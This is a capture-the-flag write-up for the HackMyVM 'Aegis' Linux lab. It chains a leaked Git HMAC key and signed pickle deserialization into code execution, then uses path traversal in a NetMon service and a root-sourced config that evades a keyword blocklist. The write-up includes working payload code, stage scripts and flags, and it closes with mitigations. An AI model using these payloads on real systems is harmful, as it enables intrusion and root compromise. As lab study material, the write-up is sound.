---
layout: page
title: "Aegis - HackMyVM Writeup"
subtitle: "Complete walkthrough of an anonymous rsync Git leak, signed pickle RCE, frame-local socket reuse, NetMon path traversal, and sourced root backup configuration in one request"
permalink: /ctf/writeups/hackmyvm/aegis/
platform: hackmyvm
machine_name: "Aegis"
difficulty: Medium
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Aegis" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Aegis</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge medium">MEDIUM</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Medium</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: OpenSSH 22, rsync 873, AegisProto 65432; Ubuntu 26.04.1, kernel 7.0.0-38"] --> B["Anonymous rsync module backup exposes aegis-client-v2.1.tar.gz and its .git history"]
    B --> C["Commit 6db9a8e leaks the hardcoded HMAC secret removed in b56146a"]
    C --> D["Signed pickle frame reaches pickle.loads() as operator"]
    D --> E["Frame introspection recovers the live AegisHandler socket from self.request"]
    E --> F["Stage script and config written to /var/tmp; NetMon RUN traversal executes stage as adrian"]
    F --> G["User flag from /home/adrian/user.txt; sudo policy allows NOPASSWD aegis-backup"]
    G --> H["Sourced root config prints id and /root/root.txt; OUTPUT_FILE=/dev/null"]
    H --> I["NetMon output returned over the original TCP socket; temporary files unlinked"]
```

> [!NOTE]
> Aegis is a Medium HackMyVM Linux machine by `mikisbd` with user and root
> submission tiers. The original solution recovers the HMAC key from leaked Git
> history, turns a signed pickle frame into in-band execution, pivots through
> NetMon to `adrian`, and abuses `aegis-backup` as root without a callback
> listener, SUID binary, root shell, or persistent target artifact. Retained
> evidence lives in the companion writeup repository; this page remains
> text-based.

---

## Phase 1: Reconnaissance & Enumeration

### 1. Target and Services

The OVA was imported as `Aegis-HMV` on the `192.168.56.0/24` VirtualBox
host-only network:

| Field | Value |
|-------|-------|
| IP address | `192.168.56.107` (DHCP) |
| MAC address | `08:00:27:27:5E:FD` |
| Hostname | `Aegis` |
| OS | Ubuntu 26.04.1 LTS (Resolute Raccoon) |
| Kernel | `7.0.0-38-generic` x86_64 |
| Interface | `enp0s3` |

The WSL workspace could not route directly to the Windows host-only adapter, so
full TCP discovery was run from Windows with a pure-Python asyncio scanner:

```powershell
python tools\scan_tcp.py 192.168.56.107
```

| Port | Service | Evidence |
|------|---------|----------|
| 22/tcp | OpenSSH `10.2p1 Ubuntu-2ubuntu3.6` | SSH banner via `ssh-keyscan` |
| 873/tcp | rsync protocol `32.0` | rsyncd banner and anonymous module listing |
| 65432/tcp | AegisProto/2.4 | ASCII banner; HMAC-SHA256 authenticated frames |

### 2. Anonymous rsync and Leaked HMAC Secret

The rsync daemon exposes one anonymously readable module:

```text
backup          Aegis Core Deployment and Client Utilities
```

```bash
rsync -av rsync://192.168.56.107/backup/ sources/backup/
```

| File | Size | Contents |
|------|------|----------|
| `README.txt` | 404 B | Identifies the official Aegis Core client |
| `aegis-client-v2.1.tar.gz` | 14,071 B | Client source and its `.git` history |

The archive contains two commits:

```text
b56146a Security: remove hardcoded HMAC secret key from repository
6db9a8e Initial release: Aegis Core client interface
```

Commit `b56146a` removed the secret from the current tree, but `6db9a8e` still
contains it:

```diff
-# HMAC Signing Key used for packet authentication
-HMAC_SECRET = b"Aeg1s-C0r3-P4ck3t-S1gn-2026!"
+# HMAC Signing Key loaded from environment variable for secure operation
+HMAC_SECRET = os.environ.get("AEGIS_SECRET_KEY", "").encode()
```

The client source defines the wire format:

```text
[4-byte big-endian payload length][32-byte HMAC-SHA256][pickle payload]
```

The signature is `HMAC-SHA256(secret, pickle_payload)`, payload size is capped
at 65,536 bytes, and a normal command is a pickled dictionary such as
`{"action": "status", "params": []}`. A signed `status` packet produced the
normal node-state response, confirming the leaked Git key authenticates the
live TCP/65432 service.

### 3. Aegis Core Service

The unit `/etc/systemd/system/aegis-core.service` runs the daemon as `operator`:

```ini
User=operator
Group=operator
ExecStart=/usr/bin/python3 /usr/local/bin/aegis-server.py
```

The recovered `/usr/local/bin/aegis-server.py` reveals two weaknesses:

- `get_secret()` reads `/etc/aegis/secret.key`, but a bare `except:` falls back
  to the hardcoded secret from Git.
- After verifying the HMAC and printing
  `Authentication successful. Deserializing command packet...`, the handler
  calls `pickle.loads(payload)` at line 62. It only checks whether the result is
  a dictionary after deserialization has already executed attacker-controlled
  reduce callables.

### 4. NetMon IPC Service

`aegis-netmon.service` runs as `adrian` with `SupplementaryGroups=operator` and
creates `/run/netmon` mode `0775`. The UNIX socket
`/run/netmon/netmon.sock` is `adrian:operator` mode `0660`, allowing the
`operator` daemon account to connect.

`/opt/netmon/netmon_service.py` accepts `LIST`, `RUN <script_path>`, and `QUIT`.
Its `RUN` branch:

1. Checks only `script_path.startswith("/opt/scripts/")`.
2. Passes the uncanonicalized path to `os.path.exists()`.
3. Runs `subprocess.run(["/bin/bash", script_path], ...)` and returns stdout
   and stderr over the IPC connection.

`/opt/scripts/../../var/tmp/.aegis_stage.sh` starts with the required prefix
but resolves to `/var/tmp/.aegis_stage.sh`, so NetMon executes the attacker
stage as `adrian`.

### 5. Backup Helper and Sudo Rule

Manual `adrian` enumeration recovered `/usr/local/bin/aegis-backup` and the
sudo policy:

```text
User adrian may run the following commands on Aegis:
    (ALL : ALL) NOPASSWD: /usr/local/bin/aegis-backup
```

The helper accepts `-c <config_path>`, applies a keyword blacklist, then runs
`source "$CONFIG"` as root:

```text
(bash|sh|nc|python|perl|eval|exec|sudo|chmod|chown|rm|mkfifo)
```

Plain `echo`, `id`, and `cat` commands are not blocked. Configuration lines are
evaluated by the root shell before the helper executes
`tar -czf "$OUTPUT_FILE" -C "$TARGET_DIR" .`.

---

## Phase 2: Initial Access and One-Request Exploit

### 1. Portable Signed Pickle RCE

The operator execution helper sends a signed pickle whose reduce callable is the
built-in `eval`:

```python
class Command:
    def __init__(self, command):
        self.command = command

    def __reduce__(self):
        expression = f"__import__('os').system({self.command!r})"
        return (eval, (expression,))
```

A useful cross-platform detail: directly reducing to `os.system` on Windows
serializes the Windows-only `nt.system` reference, and the Linux target replies
`[-] Daemon execution error: No module named 'nt'`. Reducing to built-in `eval`
defers the import until unpickling on the target. The final one-shot payload
uses the built-in `exec` for multi-line code.

Manual enumeration used this primitive to stage a temporary `operator` SSH key,
confirming host details, service files, user/group relationships, and NetMon
output. That key was later removed from `/home/operator/.ssh`; the final exploit
does not require it.

### 2. Frame-Local Socket Recovery

The Aegis handler is a `socketserver.BaseRequestHandler`, so `self.request` in
`AegisHandler.handle()` is the live TCP connection. When the pickle reduced to
`exec` runs, `AegisHandler.handle` is the caller frame on the target's CPython.
The payload recovers the connection with:

```python
handler_socket = sys._getframe(1).f_locals['self'].request
```

This avoids a reverse listener, an SSH key, and a second request. The payload:

1. Writes `/var/tmp/.aegis_stage.sh` and `/var/tmp/.aegis_bk.conf`.
2. Connects to `/run/netmon/netmon.sock` as `operator`.
3. Sends `RUN /opt/scripts/../../var/tmp/.aegis_stage.sh`.
4. Reads the entire NetMon response and sends `QUIT`.
5. Deletes both temporary files.
6. Writes the captured output to `handler_socket`, the original AegisProto
   connection.

The stage runs as `adrian`:

```bash
#!/bin/bash
echo '=== stage_identity ==='
id
echo '=== user_flag ==='
cat /home/adrian/user.txt
echo '=== backup_output ==='
sudo -n /usr/local/bin/aegis-backup -c /var/tmp/.aegis_bk.conf
```

The config sourced as root by `aegis-backup` is:

```bash
TARGET_DIR=/etc
OUTPUT_FILE=/dev/null
echo "[*] root_context: $(id)"
cat /root/root.txt
```

The config avoids every blacklist token while `echo` and `cat` execute in the
root shell. `OUTPUT_FILE=/dev/null` also prevents a backup archive from being
created.

### 3. Verified In-Band Transcript

The final signed payload is 1,364 bytes and produces this response in one
request:

```text
[+] Authentication successful. Deserializing command packet...

=== NETMON OUTPUT ===
[+] NetMon Diagnostic IPC Console v1.2
[+] Type LIST, RUN <script>, or QUIT

netmon> [*] Executing /opt/scripts/../../var/tmp/.aegis_stage.sh under UID 1002...
[+] Process finished with exit code 0:
=== stage_identity ===
uid=1002(adrian) gid=1002(adrian) groups=1002(adrian),37(operator)
=== user_flag ===
HMV{14e1fbea8f8a571b7dff473d102521dd}
=== backup_output ===
[*] root_context: uid=0(root) gid=0(root) groups=0(root)
HMV{ca323257ea9f900f5e38fefa0ccabcd6}
[*] Creating backup of /etc...
[+] Backup successfully saved to /dev/null
netmon> 
=== END ===
[+] Packet processed successfully.
```

After cleanup, a direct target check confirmed the stage and config were absent.
The temporary operator SSH key was also removed; SSH with that key then failed
while a package-level rerun of the solver still recovered both flags.

---

## Comparison With Published Approaches

| Topic | Common published approach | This live-lab implementation |
|-------|---------------------------|------------------------------|
| HMAC recovery | Git history leak | Independently recovered and verified live; source also exposes hardcoded fallback |
| Operator code execution | Reverse shell or SSH key staging | One signed pickle; no reverse listener or callback |
| Output channel | Separate listener or interactive shell | Reuses the active `AegisHandler` socket through frame-local introspection |
| NetMon pivot | Traversal to adrian shell or adrian SSH key | Stage runs as adrian and stdout returns over the NetMon IPC socket |
| User flag | Shell as adrian | Returned in the original TCP response |
| Root | Blacklist bypass then SUID bash or persistent mechanism | Config prints root context and flag to helper stdout; no SUID or root shell |
| Root artifact | Backup archive or staged files often remain | `OUTPUT_FILE=/dev/null`; stage and config are unlinked after capture |
| Requests | Multiple connections or callback | One 1,364-byte signed request returns both flags |

---

## Automated Exploitation

`tools/aegis_solver.py` is a standard-library-only solver. Run it from the
companion package root:

```powershell
python tools\aegis_solver.py 192.168.56.107
```

It imports `InBandNetMonExploit`, serializes it with pickle, signs the frame,
sends one AegisProto request, and requires the response to contain adrian's
`uid=1002`, the root `uid=0` context, and both flags. It writes structured
evidence to `loot/solver-run.json`:

```json
{
  "target": "192.168.56.107",
  "port": 65432,
  "payload_bytes": 1364,
  "transport": "single signed AegisProto/2.4 request",
  "adrian_identity": "uid=1002(adrian) gid=1002(adrian) groups=1002(adrian),37(operator)",
  "root_context": "uid=0(root) gid=0(root) groups=0(root)",
  "user_flag": "HMV{14e1fbea8f8a571b7dff473d102521dd}",
  "root_flag": "HMV{ca323257ea9f900f5e38fefa0ccabcd6}"
}
```

The verified run completed after the temporary operator key was removed.

---

## Flags

| Stage | Flag | Source |
|-------|------|--------|
| User | `HMV{14e1fbea8f8a571b7dff473d102521dd}` | `/home/adrian/user.txt` read by the NetMon stage |
| Root | `HMV{ca323257ea9f900f5e38fefa0ccabcd6}` | `/root/root.txt` read by the sourced backup config |

Both raw flags are 38 bytes including the trailing newline.

---

## Key Takeaways & Mitigation

1. **Rotate and remove leaked secrets from Git history.** The HMAC key removed
   in the latest commit was still in the prior commit and authenticated the
   live service. A hardcoded fallback in `get_secret()` makes a missing key file
   fail open instead of closed.
2. **HMAC integrity does not make pickle safe.** Anyone who learns the key
   controls deserialization. Replace pickle with schema-validated JSON and
   validate allowed actions and parameter types before dispatch.
3. **Existing connections can carry exfiltrated output.** The handler socket was
   recoverable through frame introspection, so no outbound callback was needed.
   Preventing reverse shells alone does not stop data flowing back in an
   authenticated response.
4. **Canonicalize paths before prefix checks.** NetMon accepted `..` traversal
   under `/opt/scripts/`. Resolve paths with `os.path.realpath()` and require
   the canonical path to stay within an allowlisted directory and be a regular
   executable file.
5. **Never source untrusted configuration as root.** Keyword grep blocklists do
   not stop `echo` or `cat`. Parse configuration as data and keep its write
   access root-controlled.
6. **Do not grant passwordless root to configurable helpers.** The
   `aegis-backup` sudo rule turned an `adrian` stage into root execution with no
   password. If a privileged helper is unavoidable, constrain its inputs and
   separate safe backup logic from shell evaluation.
7. **Build cleanup and rerun verification into the proof.** The payload writes
   the backup stream to `/dev/null`, removes its stage and config, and was rerun
   after removing manual SSH access, confirming the result does not depend on
   persisted state.

---

*Writeup by: vulnquest58 | Date: 19 December 2026*
